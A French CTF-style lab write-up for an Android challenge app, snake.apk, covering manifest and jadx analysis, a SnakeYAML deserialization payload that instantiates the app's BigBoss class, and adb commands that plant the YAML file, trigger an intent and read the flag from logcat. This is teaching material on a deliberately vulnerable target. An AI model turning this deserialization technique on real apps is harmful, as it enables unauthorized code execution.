# LAB 19 — snake.apk 

> **Vulnérabilité ciblée :** Désérialisation dangereuse via **SnakeYAML** permettant l'instanciation arbitraire de classes Java et l'exfiltration du flag via logcat.

---

##  Reconnaissance & Analyse Statique

<img width="1154" height="489" alt="image" src="https://github.com/user-attachments/assets/0a6cefc5-eae2-4fe8-b409-85fc7e209924" />


L'analyse du `AndroidManifest.xml` révèle immédiatement un indice : l'application demande un accès au stockage externe, ce qui est inhabituel et suspect.

```xml
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
```

L'ouverture du code dans **jadx-gui** confirme la piste. `MainActivity` embarque plusieurs protections classiques (détection root, détection Frida), mais contient surtout une logique conditionnelle critique :
<img width="1178" height="517" alt="image" src="https://github.com/user-attachments/assets/72727a8d-fbd5-4515-94a2-4d9de925aa3a" />

- L'intent doit contenir la clé `SNAKE` avec la valeur `BigBoss`
- Si la condition est remplie, l'app tente de lire `/storage/emulated/0/snake/Skull_Face.yml`

La classe `BigBoss` est également identifiée. Son constructeur appelle une **fonction native** `stringFromJNI`, convertit le résultat de l'hexadécimal vers ASCII, puis affiche la sortie dans logcat — à condition d'être instanciée avec la chaîne exacte `"Snaaaaaaaaaaaaaake"`.

```java
public BigBoss(String str) {
    String stringFromJNI = stringFromJNI(str);
    if (str.equals("Snaaaaaaaaaaaaaake")) {
        Log.d("BigBoss: ", hexToAscii(stringFromJNI));
    }
}
```

---

##  Identification & Construction de l'Exploit

Le fichier YAML est parsé par **SnakeYAML** sans aucune restriction de type. Ce parseur, en configuration par défaut, permet d'**instancier n'importe quelle classe Java** directement depuis le contenu du fichier — une vulnérabilité de désérialisation classique.

Le payload est simple et direct :

```yaml
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```

Ce payload force SnakeYAML à créer un objet `BigBoss` avec l'argument attendu, déclenchant automatiquement la chaîne : appel natif → décodage hexadécimal → affichage du flag dans logcat.

---

##  Exploitation

On prépare l'environnement et on dépose le payload :

```bash
# Créer le dossier attendu par l'application
adb shell mkdir -p /storage/emulated/0/snake

# Déposer le fichier YAML malveillant
adb push Skull_Face.yml /storage/emulated/0/snake/Skull_Face.yml

# Déclencher la logique via un intent personnalisé
adb shell am start -n com.pwnsec.snake/.MainActivity -e SNAKE BigBoss
```

L'interface ne montre rien — c'est attendu. Toute la sortie transite exclusivement par les logs système.

---

##  Récupération du Flag

```bash
adb logcat | grep -i "PWNSEC"
```

Le flag apparaît dans logcat dès l'instanciation de `BigBoss` par le parseur YAML.

<img width="1150" height="71" alt="image" src="https://github.com/user-attachments/assets/4fcf3f3d-20ba-4f3b-90ae-064de070c3b9" />

>  **Flag récupéré !**

---

